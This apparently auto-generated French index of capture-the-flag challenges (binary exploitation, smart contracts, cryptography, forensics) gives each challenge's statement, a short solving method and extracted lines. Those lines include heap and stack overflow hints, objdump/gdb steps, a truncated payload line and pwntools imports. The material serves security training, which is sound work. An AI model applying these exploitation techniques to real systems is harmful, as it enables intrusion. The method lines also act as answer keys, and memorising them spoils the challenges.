- Énoncé : > The "secure" echo service welcomes you politely… but what if you don’t stay polite? > Can you make it reveal the hidden flag? > You can download the program file [here](https://challenge-files.cylabacademy.net/library/bc639085751675971179f37681332a8983b7d71050a81e9717babe96e1b34393/vuln) and sourc
  - `Méthode : **read() overflow (offset 40)**.`

## 758 — Pizza Router — binary-exploitation #758
- Énoncé : > Plan the fastest pizza drone routes and snag a slice of the flag. Download `router` plus > `city1.map`, `city2.map` and `city3.map`, then optimize the delivery path.
  - `objdump -d router | grep -A3 '<win>:' # adresse de la fonction gagnante`
  - `from pwn import *`
  - `supplémentaire ou d'une exécution sous `gdb` avec un `reroute` d'indice 0.`
  - `l'exploit ne fonctionne qu'avec des adresses calculées depuis la base.`

## 763 — Heap Havoc — binary-exploitation #763
- Énoncé : > A two-argument program with a heap overflow (not a stack smash). It copies your first argument into > a small heap buffer with an unbounded `strcpy`, and that buffer sits right before a second heap > struct that holds an exit-time callback function pointer. Overflow the first buffer to overwrite >
  - `> A two-argument program with a heap overflow (not a stack smash). It copies your first argument into`
  - `> a small heap buffer with an unbounded `strcpy`, and that buffer sits right before a second heap`
  - `> struct that holds an exit-time callback function pointer. Overflow the first buffer to overwrite`
  - `essentielle avec un « stack smash », et c'est ce qui rend l'exploit si direct.`
  - `objdump -d vuln | grep -A2 '<winner>:'`
  - `objdump -s -j .data vuln | head # zone de données pour un pointeur valide`
  - ``0x080492b6` et `0x0804c040` rencontrées lors de nos essais doivent être revalidées avec `objdump``
  - `./vuln "$(python3 -c 'import sys; sys.stdout.buffer.write(`
  - `gdb -q ./vuln`
  - `(gdb) break *0x080492b6 # winner(), adresse relevée à l'étape 1`

## Guessing Game 2 — binary-exploitation #89
- Méthode : format string (fuite canari + lecture GOT) + ret2libc 32 bits
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## Guessing Game 1 — binary-exploitation #90
- Méthode : rand() sans srand + ROP syscall execve sur binaire statique
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## Access_Control — blockchain #723
- Méthode : fonction changeOwner sans contrôle d'acces
- Énoncé : > eth node xebec.cylabacademy.net:<port>

## 744 — Front_Running — blockchain #744
- Énoncé : > A mysterious vault has been discovered on the blockchain. It's programmed to release a secret flag to anyone who can provide the correct pre-image to a specific hash. A Victim Bot has found the answer and is trying to submit it, but they are being very stingy with their gas price.
  - `- `unlock(string)` — vérifie que l'argument est bien le pré-image du hash stocké, puis marque le coffre comme déverrouillé ;`

## 753 — Reentrance — blockchain #753
- Énoncé : > The lead developer at SecureBank Corp is back. He claims he's patched the vault and created the > ultimate, unhackable Ethereum contract. Your mission: Drain the vault down to 0 and force the > contract to surrender the flag.

## Smart_Overflow — blockchain #760
- Méthode : integer overflow uint256 sur le solde (Solidity 0.6)
- Énoncé : > eth node xebec.cylabacademy.net:<port>
  - `Méthode : **integer overflow uint256 sur le solde (Solidity 0.6)**.`

## Pixelated — cryptography #100
- Méthode : addition pixel à pixel
- Énoncé : > I have these 2 images, can you make a flag out of them? > [scrambled1.png](https://challenge-files.cylabacademy.net/library/fa686cfe375627b0131e670a19ec4775a873562ee3006dae8a40796e3e2b5e3c/scrambled1.png) [scrambled2.png](https://challenge-files.cylabacademy.net/library/fa686cfe375627b0131e670a19e

## 107 — Scrambled: RSA — Cryptography — cryptography #107
- Énoncé : > Hmmm I wonder if you have learned your lesson... Let's see if you understand RSA and how the encryption works.
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>``

## Play Nice — cryptography #114
- Méthode : chiffre de Playfair 6x6 : déchiffrement avec la clé publiée en clair
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## 120 — It's Not My Fault 2 — Cryptography — cryptography #120
- Énoncé : > What do you mean RSA with CRT has an attack that's not a fault attack?
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>` + source `not_my_fault_again.py``
  - `Kali n'a ni Sage ni pari/flint ; `pip3 install --break-system-packages python-flint` fournit`
  - `8 processus (`mp.get_context("fork")` — **attention**, en Python 3.14 le contexte par défaut est`

## It's Not My Fault 1 — cryptography #123
- Méthode : attaque par reseau (lattice) sur un RSA avec exposant petit et message court
- Technique : attaque par reseau (lattice) sur un RSA avec exposant petit et message court.
- Énoncé : > fichier du challenge

## Easy Peasy — cryptography #125
- Méthode : OTP a compteur : retour a zero du keystream
- Énoncé : > A one-time pad is unbreakable, but can you manage to recover the flag? (Wrap with <REDACTED>)

## Compress and Attack — cryptography #127
- Méthode : oracle de compression (CRIME)
- Énoncé : > Your goal is to find the flag.

## Clouds — cryptography #136
- Énoncé : > Cloud watching is a lot of fun! There are so many different shapes you see in them, and so many different types. They even inspired me to dig up an old cipher I once found to store notes about them. See if you can decrypt them!
  - ``clouds.py` (Python 2.7) chiffre des blocs de 8 octets, clé de 40 octets = 5 sous-clés,`
  - `y = g(x XOR k_i) * (k_i | 1) mod 2^64 g = inversion des 64 bits`
  - `**Lemma 1** : pour `A`, `B` pairs, `A XOR B = Δ ⟺ A + B = Δ`.`
  - `**Récupérer `o_i = k_i | 1`** : soit une paire avec `x XOR x' = Δ` (les valeurs `A = g(x XOR k_i)`,`
  - ``A' = g(x' XOR k_i)` vérifient alors `A XOR A' = Δ`). Si `A` est pair, Lemma 1 donne`
  - `La récupération de `k_1` se fait donc **autrement** : avec deux clairs `P` et `P XOR 2^63`,`
  - `on a `u' = u XOR 1` (car `g(2^63) = 1`), donc`
  - ``k_1 = g(y · o_1^(-1)) XOR P` avec la vérification `k_1 | 1 == o_1`.`
  - `python3 _z_136_solve.py selftest 2048 # 8 graines OK`
  - `python3 _z_136_solve.py <host> <port> 2048 # instance réelle (~2 min)`

## Double DES — cryptography #140
- Méthode : meet-in-the-middle sur 2DES
- Énoncé : > I wanted an encryption service that's more secure than regular DES, but not as slow as 3DES... The flag is not in standard format.

## Mod 26 — cryptography #144
- Énoncé : > Cryptography can be easy, do you know what ROT13 is?
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## New Vignere — cryptography #148
- Méthode : cryptanalyse par contraintes de format
- Énoncé : > Another slight twist on a classic, see if you can recover the flag. (Wrap with <REDACTED>) > [new_vignere.py](https://challenge-files.cylabacademy.net/library/812a0725cb6c07015bb0db4cdd6760bdd47e63cf9b2ad634fe227017f57b7393/new_vignere.py) emfakcakmklfajnnlpekfpkndlmildnmnnljenfckbalpglfnknaonebfc

## No Padding, No Problem — cryptography #154
- Méthode : oracle RSA multiplicatif
- Énoncé : > Oracles can be your best friend, they will decrypt anything, except the flag's ciphertext. How will you break it?

## New Caesar — cryptography #158
- Méthode : base16 + cesar sur 16 caractères
- Énoncé : > We found a brand new type of encryption, can you break the secret code? (Wrap with <REDACTED>) > cbdabldadbplblcnpfpnpapapecpcn [new_caesar.py](https://challenge-files.cylabacademy.net/library/a4ec3b6aac9c3a1d144a110e0d644cc768354f37cff6a97141bfdfa48b4433f8/new_caesar.py)

## Dachshund Attacks — cryptography #159
- Méthode : attaque de Wiener sur petit d
- Énoncé : > What if $$d$$ is too small?

## Mind your Ps and Qs — cryptography #162
- Méthode : RSA + factordb + inversion
- Énoncé : > In RSA, a small $$e$$ value can be problematic, but what about $$N$$? Can you decrypt this? > [values](https://challenge-files.cylabacademy.net/library/4a3b1aca528881eece43ed483e527d3700c5e388eb5ab2291015dbd67a809f31/values)

## It is my Birthday 2 — cryptography #169
- Méthode : collision SHA-1 a préfixe fixe + suffixe impose de 1000 octets
- Énoncé : > invite.pdf + shattered-1/2.pdf (shattered.io)

## Mini RSA — cryptography #188
- Méthode : exposant petit + balayage de k
- Énoncé : > What happens if you have a small exponent? There is a twist though, we padded the plaintext so that $$(M ** e)$$ is just barely larger than $$N$$. Let's decrypt this: > [values](https://challenge-files.cylabacademy.net/library/28a2479cff9eab20837067152fcead0a079e378b38249280192aef28a975269a/values

## b00tl3gRSA2 — cryptography #2
- Méthode : e et d inverses
- Énoncé : > In RSA d is a lot bigger than e, why don't we use d to encrypt instead of e?

## corrupt-key-1 — cryptography #207
- Méthode : récupération de clé RSA : n et e intacts, d nul, p partiellement efface -> FactorDB / Coppersmith
- Énoncé : > fichiers picoMini (endpoints de l'instance)

## XtraORdinary — cryptography #208
- Méthode : XOR avec chaînes connues + clé répétée
- Énoncé : > Check out my new, never-before-seen method of encryption! I totally invented it myself. I added so many for loops that I don't even know what it does. It's extraordinarily secure!
  - `Méthode : **XOR avec chaînes connues + clé répétée**.`

## triple-secure — cryptography #209
- Méthode : gcd des modules partages
- Énoncé : > To get the flag, you must break RSA not once, but three times!

## Tapping — cryptography #21
- Méthode : morse
- Énoncé : > Theres tapping coming in from the wires.

## spelling-quiz — cryptography #210
- Méthode : substitution + vote majoritaire
- Énoncé : > I found the flag, but my brother wrote a program to encrypt all his text files. He has a spelling quiz study guide too, but I don't know if that helps.

## corrupt-key-2 — cryptography #211
- Méthode : exposition partielle de clé RSA : bits connus de p + n -> Howgrave-Graham/Coppersmith puis déchiffrement
- Énoncé : > fichiers picoMini (endpoints de l'instance)

## college-rowing-team — cryptography #212
- Méthode : petit exposant + racine cubique
- Énoncé : > I just joined my college's rowing team! To make a good first impression, I started sending my teammates positive automated messages every day. I even send them flags from time to time!

## basic-mod1 — cryptography #253
- Méthode : mod 37 + charset

## basic-mod2 — cryptography #254
- Méthode : mod 41 + inverse modulaire
- Énoncé : > A new modular challenge! > Download the message [here](https://challenge-files.cylabacademy.net/library/8493f8b1c07d84e858fa52d3dacdc63752275286da7a30b69fab36993eafb5ea/message.txt). > > Take each number mod 41 and find the modular inverse for the result. Then map > to the following character set:

## credstuff — cryptography #261
- Méthode : index parallele + ROT13
- Énoncé : > We found a leak of a blackmarket website's login credentials. Can you find the > password of the user `cultiris` and successfully decrypt it? > Download the leak [here](https://challenge-files.cylabacademy.net/library/7f760cee144ac7237469fd6bfab7c748d6f1d101ca47c101187ca7d8f5c721f0/leak.tar). > > 

## morse-code — cryptography #280
- Méthode : morse audio (enveloppe d'energie)
- Énoncé : > Morse code is well known. Can you decrypt this? > Download the file [here](https://challenge-files.cylabacademy.net/library/3728bfa4e8314fddd6b7e9f3fae9cb453b459a0bd4b3a29a9224701152f0cd89/morse_chal.wav). > > Wrap your answer with <REDACTED>, put underscores in place of pauses, and use all upperc

## NSA Backdoor — cryptography #283
- Méthode : Pollard p-1 + Pohlig-Hellman + ordre de 3
- Énoncé : > I heard someone has been sneakily installing backdoors in open-source > implementations of Diffie-Hellman... I wonder who it could be... ;) > - [gen.py](https://challenge-files.cylabacademy.net/library/3fc119584f6ac475413bc32771b3db55b6b09149979eacef24f15166ce454a9c/gen.py) > - [output.txt](https:

## rail-fence — cryptography #289
- Méthode : rail fence 4 rails

## Sequences — cryptography #297
- Méthode : exponentiation matricielle
- Énoncé : > I wrote this linear recurrence function, can you figure out how to make it run > fast enough and get the flag? > Download the code here [sequences.py](https://challenge-files.cylabacademy.net/library/45d82e383fd50225799f78790618dca400da46d59748762e022b12e4aafaebd3/sequences.py) > > Note that even 

## la cifra de — cryptography #3
- Méthode : vigenere avec clé derivee du clair connu
- Énoncé : > I found this cipher in an old book.

## substitution0 — cryptography #307
- Méthode : substitution monoalphabetique
- Énoncé : > A message has come in but it seems to be all scrambled. Luckily it seems to > have the key at the beginning. Can you crack this substitution cipher? > Download the message [here](https://challenge-files.cylabacademy.net/library/c81cd186dacb4ad82560df3b81fe365fc1c38a1c7dca9a73a9604c5345ab4473/messa

## substitution1 — cryptography #308
- Méthode : substitution monoalphabetique
- Énoncé : > A second message has come in the mail, and it seems almost identical to the first one. Maybe the same thing will work again. > Download the message [here](https://challenge-files.cylabacademy.net/library/2b9afd354b9804667c07bd1cddecd56fa43db5878bca2dbe74c87dff1344e5c6/message.txt).

## substitution2 — cryptography #309
- Méthode : hill-climbing quadgrammes + alignement
- Énoncé : > It seems that another encrypted message has been intercepted. The encryptor > seems to have learned their lesson though and now there isn't any punctuation! > Can you still crack the cipher? > Download the message [here](https://challenge-files.cylabacademy.net/library/696c6874056837b137b48e23a74d

## Flags — cryptography #31
- Méthode : drapeaux de signalisation maritime (ICS)
- Énoncé : > What do the [flags](https://challenge-files.cylabacademy.net/library/187296d0c352a8451662153842fc9794b9f247a1ac949978113ddfcb9a1bb76f/flag.png) mean?

## Sum-O-Primes — cryptography #310
- Méthode : n et p+q -> trinome
- Énoncé : > We have so much faith in RSA we give you not just the product of the primes, > but their sum as well! > - [gen.py](https://challenge-files.cylabacademy.net/library/81a018042d8d86e3e85dbdcd77f6b6a1cf6f829182e6fee61f938882ddcf03d2/gen.py) > - [output.txt](https://challenge-files.cylabacademy.net/lib

## transposition-trial — cryptography #312
- Méthode : transposition par blocs de 3
- Énoncé : > Our data got corrupted on the way here. Luckily, nothing got replaced, but every block of 3 got scrambled around! The first word seems to be three letters long, maybe you can use that to recover the rest of the message. > Download the corrupted message [here](https://challenge-files.cylabacademy.n

## Very Smooth — cryptography #315
- Méthode : Pollard p-1
- Énoncé : > Forget safe primes... Here, we like to live life dangerously... >:) > - [gen.py](https://challenge-files.cylabacademy.net/library/196f6e0d60a026ece6c2713a163cac263c8492aaa0173803ff2a9aace97870d4/gen.py) > - [output.txt](https://challenge-files.cylabacademy.net/library/196f6e0d60a026ece6c2713a163ca

## Vigenere — cryptography #316
- Méthode : vigenere clé CYLAB
- Énoncé : > Can you decrypt this message? > Decrypt this [message](https://challenge-files.cylabacademy.net/library/848831bc0df5e68fe8f320c91c47f635bce35a7c8236c696f9478bfaf39cfd10/cipher.txt) using this key "CYLAB".

## HideToSee — cryptography #351
- Méthode : steghide + atbash
- Énoncé : > How about some hide and seek heh? > Look at this image [here](https://challenge-files.cylabacademy.net/library/8033762450472ffeea8ef74c4098556d749abc1f4e836b849798e18e9554e5e5/atbash.jpg).

## PowerAnalysis: Warmup — cryptography #364
- Méthode : cpa
- Énoncé : > Measure the power consumption of the CPU while it runs AES; leak the key.
  - `Le service (`nc chatelaine.cylabacademy.net 42342`) accepte 16 octets de plaintext en`

## PowerAnalysis: Part 1 — cryptography #365
- Méthode : cpa
- Énoncé : > Only a very limited number of measurements; traces.zip is provided.

## PowerAnalysis: Part 2 — cryptography #366
- Méthode : leak oracle
- Énoncé : > The encryption leaks one bit per computation.

## ReadMyCert — cryptography #367
- Méthode : openssl req -text
- Énoncé : > How about we take you on an adventure on exploring certificate signing requests > Take a look at this CSR file [here](https://challenge-files.cylabacademy.net/library/936e82e74aef68c1a8fcc80b032ea33d65adda1f04b5c46085d44a5d6ff7cb71/readmycert.csr).
  - `Méthode : **openssl req -text**.`
  - `Le fichier est une **CSR** (Certificate Signing Request). `openssl req -in file.csr -noout -text` affiche le sujet, et le flag est dans le champ `CN`.`

## rotation — cryptography #373
- Méthode : rot13
- Énoncé : > You will find the flag after decrypting this file > Download the encrypted flag [here](https://challenge-files.cylabacademy.net/library/87b38d23d72ad6f1aa572b3fb1ba217ddb7476a432e8810b51a3ff40caad8ac1/encrypted.txt).

## 379 — SRA — Cryptography — cryptography #379
- Énoncé : > I just recently learnt about the SRA public key cryptosystem... or wait, was > it supposed to be RSA? Hmmm, I should probably check...
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>` + source `chal.py``

## waves over lambda — cryptography #38
- Méthode : cryptanalyse par substitution
- Énoncé : > We made a lot of substitutions to encrypt this. Can you decrypt it?

## Mr-Worldwide — cryptography #40
- Méthode : geolocalisation -> initiales
- Énoncé : > A musician left us a [message](https://challenge-files.cylabacademy.net/library/1c5f1bab1a3c5a977353b740cb58a88381e3a9fd0ea26b4a3a1bfe5c2ffdb021/message.txt). What's it mean?

## C3 — cryptography #407
- Méthode : cipher cyclique + selfinput cubique
- Énoncé : > This is the Custom Cyclical Cipher! > > Download the ciphertext [here](https://challenge-files.cylabacademy.net/library/fb4743509774955556141c96d067e6eabc71a6b5d566329b2ab0a53c102e9e13/ciphertext). > > Download the encoder [here](https://challenge-files.cylabacademy.net/library/fb47435097749555561

## Custom encryption — cryptography #412
- Méthode : diffie-hellman + xor + division
- Énoncé : > Can you get sense of this code file and write the function that will decode the given encrypted file content. > > Find the encrypted file here [flag_info](https://challenge-files.cylabacademy.net/library/98cdf4861b6c249cc4b06324768d9fbe57cc1cd8512fce4d03595601f380fc0f/enc_flag) and [code file](htt
  - `Méthode : **diffie-hellman + xor + division**.`

## 417 — flag_printer — cryptography #417
- Énoncé : L'énoncé raconte qu'une imprimante à flag a été encodée avec un schéma d'encodage « vraiment cool », et que son propriétaire n'arrive plus à y accéder : il faut retrouver le flag.
  - ``python-flint` fait la même chose beaucoup plus vite :`

## interencdec — cryptography #418
- Méthode : base64 x2 puis caesar
- Énoncé : > Can you get the real meaning from this file. > > Download the file [here](https://challenge-files.cylabacademy.net/library/ff83d237e254069296a4d13eb3ff6a79b5a906b779d8ff391f6dd9ceecad43ae/enc_flag).
  - `Méthode : **base64 x2 puis caesar**.`

## rsa_oracle — cryptography #422
- Méthode : oracle RSA + blindage + openssl
- Énoncé : > Can you abuse the oracle? > > An attacker was able to intercept communications between a bank and a fintech company. They managed to get the [message](https://challenge-files.cylabacademy.net/library/0d44678c5a09bacc6d0ff4226f7ed3e66bc9f62c37de7a58fc588bad8eb76f88/secret.enc) (ciphertext) and the 
  - `Méthode : **oracle RSA + blindage + openssl**.`

## Easy1 — cryptography #43
- Méthode : OTP additive (vigenere)
- Énoncé : > The one time pad can be cryptographically secure, but not when you know the key. Can you solve this? > We've given you the encrypted flag, key, and a table to help `UFJKXQZQUNB` with the key of `SOLVECRYPTO`. Can you use this [table](https://challenge-files.cylabacademy.net/library/14a944b4b00c6d6

## EVEN RSA CAN BE BROKEN??? — cryptography #470
- Méthode : N pair -> p=2
- Énoncé : > This service provides you an encrypted flag. Can you decrypt it with just N & e?

## Guess My Cheese (Part 1) — cryptography #473
- Méthode : chiffrement affine + oracle d'encryption (CHEDDAR) -> 312 clés
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## Guess My Cheese (Part 2) — cryptography #474
- Méthode : hash salt brute force
- Énoncé : > The imposter fooled us last time, so we strengthened our defenses!
  - `Méthode : **hash salt brute force**.`
  - `Le service (`nc` sur l'instance) affiche un SHA-256 (64 hex), puis demande`
  - `Chaque nouvelle connexion affiche un hash different. Il faut donc brute-forcer **dans la même`
  - `1. **le fromage est mis en minuscules** dans le hash (`Butterkase` -> `butterkase`) ;`
  - `- Un hash qui change à chaque connexion n'est pas forcement hors de portee : si l'entropie du`
  - `- Vérifier la **casse** : le hash utilise `lower()`, la comparaison du nom attend la casse`

## hashcrack — cryptography #475
- Méthode : craquage MD5/SHA1/SHA256
- Énoncé : > A company stored a secret message on a server which got breached due to the admin using weakly hashed passwords. Can you gain access to the secret stored within the server?

## 493 — ChaCha Slide — cryptography #493
- Énoncé : Un service (`nc verbal-sleep.picoctf.net <port>`) affiche le source Python du challenge, puis deux couples `(ciphertext, tag)` produits par **ChaCha20-Poly1305**, et attend un troisième blob de notre choix à déchiffrer et vérifier. Si le message déchiffré contient la phrase objectif `But it's only s
  - `1. `C1 XOR C2 = P1 XOR P2` : c'est un two-time pad. Les deux plaintexts étant connus (constantes du source), on récupère le keystream directement par `ks = C1 XOR P1`.`

## 495 — Ricochet (Crypto / Radio) — cryptography #495
- Énoncé : > I bought this robot to help me locate flags, but the controller is stuck in a demo loop where the robot just goes in circles. Can you exploit the encryption between the controller to navigate the robot to the flag?
  - `On joue le controller : `wait_message` ne vérifie pas `src` et **ne vide pas** le buffer`
  - `dialogue** dans le buffer du robot : `ack("",0), resp(cmd0,1), ack("",2), resp(cmd1,3), …``

## Crack the Power — cryptography #522
- Méthode : racine e-ieme exacte
- Énoncé : > We received an encrypted message. The modulus is built from primes large enough that factoring them isn’t an option, at least not today. See if you can make sense of the numbers and reveal the flag. > Download the [message](https://challenge-files.cylabacademy.net/library/045cb85019ff34b1046bdea29

## john_pollard — cryptography #6
- Méthode : factorisation RSA (Pollard rho)
- Énoncé : > Sometimes RSA certificates are breakable > Certificates: [certificates](https://challenge-files.cylabacademy.net/library/3eb471c919b06785e45c7aeefd03b3f17638a2d190e3bc31ee3b5cec01832ac8/cert)

## rsa-pop-quiz — cryptography #61
- Méthode : quiz RSA interactif
- Énoncé : > Class, take your seats! It's PRIME-time for a quiz...

## 13 — cryptography #62
- Énoncé : > Cryptography can be easy, do you know what ROT13 is? `npnqrzl{<REDACTED>}`

## caesar — cryptography #64
- Méthode : caesar : brute force + score
- Énoncé : > Decrypt this message. > Message: [message](https://challenge-files.cylabacademy.net/library/eb4325fac37933de66857090e6c78c226267394ccaf5c079ff593e3e33b4b95a/data.enc)

## 68 — The Numbers — cryptography #68
- Énoncé : Une image contenant la suite « The numbers... what do they mean? » est fournie : elle affiche des nombres séparés par des espaces, encadrés d'accolades. L'indice précise que le flag est au format habituel, en majuscules et accolades comprises.
  - `Python indexe les chaînes à partir de 0, l'alphabet A1Z26 à partir de 1. Utiliser directement`

## Black Cobra Pepper — cryptography #701
- Méthode : AES lineaire -> algebre GF(2)
- Énoncé : > i like peppers. (change!) > [chall.py](https://challenge-files.cylabacademy.net/library/91e27d051904682244445ade0731de93da2d986ad610b747c9874bd821c2f89e/chall.py) > [output.txt](https://challenge-files.cylabacademy.net/library/91e27d051904682244445ade0731de93da2d986ad610b747c9874bd821c2f89e/output

## ClusterRSA — cryptography #702
- Méthode : RSA multiprime (4 facteurs)
- Énoncé : > A message has been encrypted using RSA, but this time something feels... more crowded than usual. Can you decrypt it? > Download the [message](https://challenge-files.cylabacademy.net/library/52b45696ca9bdbc76f3ae75fe4702b362c905813821075841f5e10f730d1db80/message.txt).

## cryptomaze — cryptography #703
- Méthode : LFSR -> clé AES

## 709 — MSS_ADVANCE Revenge — cryptography #709
- Énoncé : `chall.py` et `output.txt` sont fournis. Le script implémente un schéma de partage de secret présenté comme une variante de Shamir — un « modified Shamir » — et `MASTER_KEY` chiffre le flag en AES-CBC.

## no. no. that's Not TRUe — cryptography #711
- Méthode : attaque en treillis NTRU (fpylll)
- Énoncé : > no. no. that's Not TRUe. that's impossible! > > Download [encryption script](https://challenge-files.cylabacademy.net/library/bf8aba3877c02751332b4ac7689f2ee42a142af38a7753e8173ccddc403e4360/encrypt.py) and [public info](https://challenge-files.cylabacademy.net/library/bf8aba3877c02751332b4ac7689f

## Related Messages — cryptography #713
- Méthode : Franklin-Reiter
- Énoncé : > Oops! I have a typo in my first message so i sent it again! I used RSA twice so this is secure right? > [chall.py](https://challenge-files.cylabacademy.net/library/d33371f1a01fd9671ac08d9ce0a486325fd0e8ed66ce83fc97ee9a5a07a64cb9/chall.py) > [output.txt](https://challenge-files.cylabacademy.net/lib

## Shared Secrets — cryptography #715
- Méthode : diffie-hellman + XOR octet
- Énoncé : > A message was encrypted using a shared secret... but it looks like one side of the exchange leaked something. Can you piece together the secret and get the flag? > Download the [message](https://challenge-files.cylabacademy.net/library/229381d5dd0dd4fa9da2439cb70d3b5dd39bc39c605506118af8c135142fa9
  - `Méthode : **diffie-hellman + XOR octet**.`

## shift registers — cryptography #716
- Méthode : bruteforce LFSR 8 bits
- Énoncé : > I learned about lfsr today in school so i decided to implement it in my program. It must be safe right? > [chall.py](https://challenge-files.cylabacademy.net/library/d252af24c7e168d84bf90bbeeceb0c43186cee51e7a92545e0f3ad799c3eedaf/chall.py) > [output.txt](https://challenge-files.cylabacademy.net/l
  - `Méthode : **bruteforce LFSR 8 bits**.`

## Small Trouble — cryptography #718
- Méthode : d petit -> Wiener
- Énoncé : > Everything seems secure; strong numbers, familiar parameters but something small might ruin it all. Can you recover the message? > Download the [message](https://challenge-files.cylabacademy.net/library/f38c357a8331785ca63ae8e6e36d20e6f8160839a03dc3bdb28e6dcaee33e15f/message.txt). And source [code

## StegoRSA — cryptography #719
- Méthode : clé privee cachee dans l'EXIF
- Énoncé : > A message has been encrypted using RSA. The public key is gone… but someone might have been careless with the private key. Can you recover it and decrypt the message? > Download the [flag](https://challenge-files.cylabacademy.net/library/4c19613e66e3f22baabf929555a826f8ebd997a002b008eb4e51dc2849ac

## Timestamped Secrets — cryptography #722
- Méthode : bruteforce du timestamp
  - `Méthode : **bruteforce du timestamp**.`

## 728 — Secure Dot Product — cryptography #728
- Énoncé : Un service calcule des produits scalaires en impliquant du matériel de clé AES, et son concepteur suppose la construction sûre. Le source `remote.py` est fourni : il faut retrouver la clé que le service divulgue, puis déchiffrer le flag.
  - `compression après `secret || m` est précisément ce que le hash divulgué représente : il suffit de`
  - `- **l'ordre des arguments** : `extend(données_ajoutées, données_connues, longueur_secret, hash)`. Les`
  - `inverser donne un message différent de celui dont on a calculé le hash.`
  - `from pwn import remote`
  - `construction de Merkle-Damgård expose son état interne comme hash intermédiaire. HMAC a été conçu`

## miniRSA — cryptography #73
- Méthode : petit exposant + balayage de k
- Énoncé : > Let's decrypt this. > Can you decrypt this [ciphertext](https://challenge-files.cylabacademy.net/library/eda4bb1f373e93620b8b14221ab1eee5b035609abf646d329514eb7e99f93c03/ciphertext)? Something seems a bit small.

## AES-ABC — cryptography #76
- Méthode : inversion du chainage ABC (addition mod 2^128)
- Énoncé : > AES-ECB is bad, so I rolled my own cipher block chaining mechanism - Addition Block Chaining! > You can find the source here: [aes-abc.py](https://challenge-files.cylabacademy.net/library/14ceae892617d933542da8acd132767238cc50c7a66a12aaa64bf045c80dfece/aes-abc.py). The AES-ABC flag is [body.enc.pp

## b00tl3gRSA3 — cryptography #78
- Méthode : RSA multiprime + Pollard rho
- Énoncé : > Why use p and q when I can use more?

## Weird File — forensics #101
- Méthode : macro VBA en base64
- Énoncé : > What could go wrong if we let Word documents run programs? (aka "in-the-clear"). > [weird.docm](https://challenge-files.cylabacademy.net/library/b99ccd7c322df5b671439cb3a077a65446b967013fe4a3036610b53e0d311bca/weird.docm)
  - `Méthode : **macro VBA en base64**.`

## Trivial Flag Transfer Protocol — forensics #103
- Méthode : export TFTP + ROT13 + steghide
- Énoncé : > Figure out how they moved the flag. > [tftp.pcapng](https://challenge-files.cylabacademy.net/library/c867f9c01ef11f33b38ca48b413b5b9b3067891682c49225c0cc97c32bcb4082/tftp.pcapng)

## Wireshark twoo twooo two twoo... — forensics #110
- Méthode : exfiltration DNS base64
- Énoncé : > Can you find the flag? > [shark2.pcapng](https://challenge-files.cylabacademy.net/library/539e234c40631ade42eca2ae91c7a24a8f1b7165b6f6ef60d2dc8c15415ae096/shark2.pcapng)
  - `Méthode : **exfiltration DNS base64**.`

## tunn3l v1s10n — forensics #112
- Méthode : reparation d'entete BMP (hauteur)
- Énoncé : > We found this file. Recover the flag. > [tunn3l_v1s10n](https://challenge-files.cylabacademy.net/library/3b5add918cb4cf98fa62ef4e05eb8c55c6c9ae547a939c6be992ee3aa656ee69/tunn3l_v1s10n)

## Disk, disk, sleuth! — forensics #113
- Méthode : strings
- Énoncé : > Use `srch_strings` from the sleuthkit and some terminal-fu to find a flag in this disk image. <a href='https://challenge-files.cylabacademy.net/library/4d6e776c4f09366b282fa45c00b74c0e348309a34f636fd6a9e4e0ee50e7345b/dds1-alpine.flag.img.gz' download>dds1-alpine.flag.img.gz</a>
  - `Méthode : **strings**.`
  - ``strings` est souvent suffisant : le flag est en clair dans le binaire.`

## Wireshark doo dooo do doo... — forensics #115
- Méthode : ROT13 dans un objet HTTP
- Énoncé : > Can you find the flag? > [shark1.pcapng](https://challenge-files.cylabacademy.net/library/e43f1616b24c48529987bf5cce4c1c835cabce4dee3c80db64593dc0ef11d8d5/shark1.pcapng)

## Surfing the Waves — forensics #117
- Méthode : hexadécimal encode dans les échantillons audio (2 derniers chiffres = bruit)
- Énoncé : > main.wav (2736 echantillons, 2736 Hz)

## Sequences — forensics #129
- Méthode : images imbriquees (ZIP)
- Énoncé : > Matryoshka dolls are a set of wooden dolls of decreasing size placed one inside another. What's the final one? > Image: [dolls.jpg](https://challenge-files.cylabacademy.net/library/c48ba7ec3de5a7143687a4363cfa559846283c6f5b87de43d08de59aec195224/dolls.jpg)

## Investigative Reversing 2 — forensics #13
- Méthode : lsb stego
- Énoncé : > A binary and an encoded BMP.
  - `Les octets au-dela du `}` sont du bruit de pile (le buffer de 50 octets n'est pas`

## MacroHard WeakEdge — forensics #130
- Méthode : fichier cache dans l'archive OOXML
- Énoncé : > I've hidden a flag in this file. Can you find it? > [Forensics_is_fun.pptm](https://challenge-files.cylabacademy.net/library/ef35dfe613527d28fe872d94179b53bc1a0497ddecf57e51d160c910be3a8e8a/Forensics_is_fun.pptm)

## Disk, disk, sleuth! II — forensics #137
- Méthode : fls + icat
- Énoncé : > All we know is the file with the flag is named `down-at-the-bottom.txt`... > [dds2-alpine.flag.img.gz](https://challenge-files.cylabacademy.net/library/37cc81e16bbabfa27473e55596d81db602310fb47340473d9e94d74cd3dc1761/dds2-alpine.flag.img.gz)

## Milkslap — forensics #139
- Méthode : LSB du canal bleu
- Énoncé : > 🥛

## Very very very Hidden — forensics #141
- Méthode : Invoke-PSImage : script PowerShell dans les 4 bits de poids faible, puis XOR
- Énoncé : > try_me.pcap (9,7 Mo)
  - `Méthode : **Invoke-PSImage : script PowerShell dans les 4 bits de poids faible, puis XOR**.`

## information — forensics #186
- Énoncé : > Files can always be changed in a secret way. Can you find the secret?
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## 19 — So Meta — forensics #19
- Énoncé : Une image `pico_img.png` est fournie avec la consigne « Find the flag in this picture ». Les indices orientent vers la notion de métadonnées de fichier (« What does meta mean in the context of files? », « Ever heard of metadata? »).
